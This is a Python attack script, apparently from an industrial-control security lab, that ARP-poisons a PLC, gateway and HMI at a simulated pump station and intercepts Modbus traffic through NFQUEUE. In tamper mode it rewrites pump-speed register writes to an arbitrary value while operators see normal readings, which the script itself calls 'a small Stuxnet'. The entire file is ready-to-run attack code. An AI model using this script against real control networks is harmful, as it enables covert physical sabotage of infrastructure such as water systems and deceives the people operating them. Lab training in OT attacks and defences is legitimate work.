#!/usr/bin/env python3
"""
OT 3 — ARP spoof + Modbus man-in-the-middle (Aquavia pump station).

Run this from the FIELD network (./lab scenario ot3-insider attaches the
attacker there). It ARP-poisons both the PLC and the firewall/gateway so
the HMI<->PLC Modbus traffic passes through us, then uses NFQUEUE so the
kernel forwards packets while scapy rewrites them in flight. This is the
reliable path (no userland re-send races): the kernel does the forwarding,
we only edit the bytes.

  monitor : just watch Modbus writes (FC5/FC6/FC16) go by.
  tamper  : rewrite pump speed writes (HR10/HR20) to a value of your choice
            while the HMI still shows what the operator typed - a small
            Stuxnet: the control room sees normal, the pump does not.

Usage (inside the attacker, field scenario):
  python3 05_mitm.py --iface eth1 --mode monitor
  python3 05_mitm.py --iface eth1 --mode tamper --speed 9999

Needs: NET_ADMIN, NET_RAW (set in compose), and the field interface name
(see `ip -brief addr` - the one on 10.10.1.0/24).
"""
import os, sys, time, argparse, threading, struct, subprocess

try:
    from scapy.all import ARP, Ether, srp, sendp, get_if_hwaddr, IP, TCP, Raw
    from netfilterqueue import NetfilterQueue
except ImportError as e:
    print(f"[!] missing dependency: {e}. This image ships scapy + netfilterqueue.")
    sys.exit(1)

PLC_IP = os.getenv("PLC_IP", "10.10.1.10")
GW_IP  = os.getenv("FIELD_GW", "10.10.1.2")   # firewall's field leg (HMI reaches us via here)
HMI_IP = os.getenv("HMI_IP", "10.10.1.5")     # HMI's field NIC (direct poller)
QUEUE_NUM = 1

stop = threading.Event()
stats = {"writes": 0, "tampered": 0}


def mac_of(ip, iface):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=2, iface=iface, verbose=False)
    return ans[0][1].hwsrc if ans else None


def poison(iface, targets):
    # targets: list of (victim_ip, victim_mac, pose_as_ip)
    while not stop.is_set():
        for vip, vmac, pose in targets:
            sendp(Ether(dst=vmac) / ARP(op=2, pdst=vip, hwdst=vmac, psrc=pose),
                  iface=iface, verbose=False)
        time.sleep(2)


def restore(iface, a_ip, a_mac, b_ip, b_mac):
    sendp(Ether(dst=a_mac) / ARP(op=2, pdst=a_ip, hwdst=a_mac, psrc=b_ip, hwsrc=b_mac),
          count=4, iface=iface, verbose=False)
    sendp(Ether(dst=b_mac) / ARP(op=2, pdst=b_ip, hwdst=b_mac, psrc=a_ip, hwsrc=a_mac),
          count=4, iface=iface, verbose=False)


def handle(pkt, mode, new_speed):
    data = pkt.get_payload()
    ip = IP(data)
    try:
        if ip.haslayer(TCP) and ip.haslayer(Raw) and (ip[TCP].dport == 502 or ip[TCP].sport == 502):
            raw = bytes(ip[Raw].load)
            # Modbus/TCP: tid(2) proto(2) len(2) uid(1) fc(1) ...
            if len(raw) >= 12:
                fc = raw[7]
                if fc in (0x05, 0x06, 0x10):  # write coil / reg / multi regs
                    start = struct.unpack(">H", raw[8:10])[0]
                    stats["writes"] += 1
                    if fc == 0x10 and start in (10, 20) and mode == "tamper":
                        cnt = struct.unpack(">H", raw[10:12])[0]
                        orig = struct.unpack(">H", raw[13:15])[0]
                        newraw = raw[:13] + struct.pack(">H", new_speed) + raw[15:]
                        ip[Raw].load = newraw
                        del ip[IP].chksum; del ip[TCP].chksum  # force recompute
                        pkt.set_payload(bytes(ip))
                        stats["tampered"] += 1
                        print(f"  [TAMPER] pump speed write HR{start}: {orig} -> {new_speed}")
                        pkt.accept(); return
                    elif fc == 0x06 and mode == "tamper" and start in (10, 20):
                        orig = struct.unpack(">H", raw[10:12])[0]
                        newraw = raw[:10] + struct.pack(">H", new_speed)
                        ip[Raw].load = newraw
                        del ip[IP].chksum; del ip[TCP].chksum
                        pkt.set_payload(bytes(ip))
                        stats["tampered"] += 1
                        print(f"  [TAMPER] pump speed (FC6) HR{start}: {orig} -> {new_speed}")
                        pkt.accept(); return
                    else:
                        print(f"  [SEE] Modbus write fc=0x{fc:02x} at {start}")
    except Exception as e:
        print(f"  (parse: {e})")
    pkt.accept()



def _field_iface(default="eth1"):
    """The attacker's NIC on the field network (10.10.1.0/24). Interface names
    depend on Docker's attach order (eth0 = IT, eth1 = field in ot3-insider),
    so detect by address instead of trusting a fixed name."""
    try:
        import subprocess
        out = subprocess.run(["ip", "-o", "-4", "addr", "show"],
                             capture_output=True, text=True, timeout=3).stdout
        for line in out.splitlines():
            if "10.10.1." in line:
                return line.split()[1]
    except Exception:
        pass
    return default


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default=None, help="field interface (default: auto-detect the 10.10.1.0/24 NIC)")
    ap.add_argument("--mode", choices=["monitor", "tamper"], default="monitor")
    ap.add_argument("--speed", type=int, default=9999)
    args = ap.parse_args()
    if not args.iface:
        args.iface = _field_iface()

    print(f"[*] MITM on {args.iface}: PLC {PLC_IP} <-> GW {GW_IP}  mode={args.mode}")
    plc_mac = mac_of(PLC_IP, args.iface)
    gw_mac  = mac_of(GW_IP, args.iface)
    hmi_mac = mac_of(HMI_IP, args.iface)
    if not plc_mac or not gw_mac:
        print(f"[!] could not resolve MACs (plc={plc_mac} gw={gw_mac}). "
              f"Right interface? Try: ip -brief addr")
        sys.exit(1)
    print(f"    PLC {PLC_IP}={plc_mac}  GW {GW_IP}={gw_mac}  HMI {HMI_IP}={hmi_mac}")

    # kernel forwards; we edit in the queue. The ot3-insider compose already
    # sets net.ipv4.ip_forward=1 (sysctls:), so only write it if it is off and
    # do not alarm the demo if /proc is read-only.
    try:
        with open("/proc/sys/net/ipv4/ip_forward") as f:
            already = f.read().strip() == "1"
    except Exception:
        already = False
    if not already:
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write("1")
        except Exception:
            print("[!] ip_forward is off and /proc is read-only; set it in compose "
                  "(sysctls: net.ipv4.ip_forward=1) - tampering still works via NFQUEUE")
    subprocess.run(["iptables", "-I", "FORWARD", "-p", "tcp", "--dport", "502",
                    "-j", "NFQUEUE", "--queue-num", str(QUEUE_NUM)], check=False)
    subprocess.run(["iptables", "-I", "FORWARD", "-p", "tcp", "--sport", "502",
                    "-j", "NFQUEUE", "--queue-num", str(QUEUE_NUM)], check=False)

    # poison: tell PLC that GW (and HMI) is us; tell GW/HMI that PLC is us
    targets = [(PLC_IP, plc_mac, GW_IP), (GW_IP, gw_mac, PLC_IP)]
    if hmi_mac:
        targets += [(PLC_IP, plc_mac, HMI_IP), (HMI_IP, hmi_mac, PLC_IP)]
    threading.Thread(target=poison, args=(args.iface, targets), daemon=True).start()
    print("[*] ARP poisoning. Ctrl+C to stop and restore.\n")

    nfq = NetfilterQueue()
    nfq.bind(QUEUE_NUM, lambda p: handle(p, args.mode, args.speed))
    try:
        nfq.run()
    except KeyboardInterrupt:
        pass
    finally:
        stop.set()
        nfq.unbind()
        subprocess.run(["iptables", "-D", "FORWARD", "-p", "tcp", "--dport", "502",
                        "-j", "NFQUEUE", "--queue-num", str(QUEUE_NUM)], check=False)
        subprocess.run(["iptables", "-D", "FORWARD", "-p", "tcp", "--sport", "502",
                        "-j", "NFQUEUE", "--queue-num", str(QUEUE_NUM)], check=False)
        restore(args.iface, PLC_IP, plc_mac, GW_IP, gw_mac)
        if hmi_mac:
            restore(args.iface, PLC_IP, plc_mac, HMI_IP, hmi_mac)
        print(f"\n[+] restored. writes seen={stats['writes']} tampered={stats['tampered']}")


if __name__ == "__main__":
    main()
